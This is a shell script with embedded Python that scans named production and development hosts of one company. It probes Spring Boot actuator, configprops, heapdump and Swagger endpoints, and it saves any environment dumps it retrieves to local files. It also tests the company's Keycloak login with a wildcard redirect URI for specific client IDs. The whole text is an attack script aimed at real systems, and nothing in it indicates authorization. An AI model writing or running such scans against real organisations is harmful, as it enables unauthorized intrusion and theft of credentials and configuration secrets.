#!/bin/bash
exec > out.log 2>&1
set -x
python3 - <<'PY'
import urllib.request,json,time
UA={"User-Agent":"Mozilla/5.0","Accept":"application/json"}
def g(u):
    r=urllib.request.Request(u,headers=UA)
    try:
        with urllib.request.urlopen(r,timeout=20) as x: return x.status,x.read().decode('utf-8','ignore')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','ignore')
    except Exception as e: return 0,"ERR:"+str(e)
hosts=["https://tms-api.coupangdev.com","https://go-cms.coupangdev.com","https://trans-bfm.coupangdev.com","https://weblog-test.coupang.com","https://tms-api.coupang.com","https://go-cms.coupang.com","https://trans-bfm.coupang.com"]
paths=["/api/actuator/env","/api/actuator","/actuator/env","/api/v3/api-docs","/api/swagger-ui/index.html","/api/actuator/mappings","/api/actuator/configprops","/api/actuator/heapdump"]
for h in hosts:
    for p in paths:
        s,b=g(h+p)
        note=b[:100].replace("\n"," ")
        print("P",h+p,s,len(b),note)
        if s==200 and p.endswith("env") and b.strip().startswith("{"):
            open("env_"+h.split("//")[1].replace(".","_")+".json","w").write(b)
# trans-bfm bfm prefix and go-cms cms-web-api
for h,pre in [("https://trans-bfm.coupang.com","/bfm"),("https://go-cms.coupang.com","/cms-web-api"),("https://go-cms.tw.coupang.com","/cms-web-api"),("https://trans-bfm.tw.coupang.com","/bfm")]:
    for p in [pre+"/actuator/env",pre+"/actuator",pre+"/v3/api-docs",pre+"/swagger-ui/index.html",pre+"/actuator/health"]:
        s,b=g(h+p)
        print("Q",h+p,s,len(b),b[:100].replace("\n"," "))
# Keycloak authorize for parcel_app/handyman
for cid in ["handyman","parcel_app"]:
    u="https://xauth.coupang.com/auth/realms/trans/protocol/openid-connect/auth?client_id=%s&response_type=code&scope=openid&redirect_uri=https://tms-api.tw.coupang.com/*"%cid
    s,b=g(u)
    print("AUTHZ",cid,s,len(b),b[:80].replace("\n"," "))
PY
echo DONE
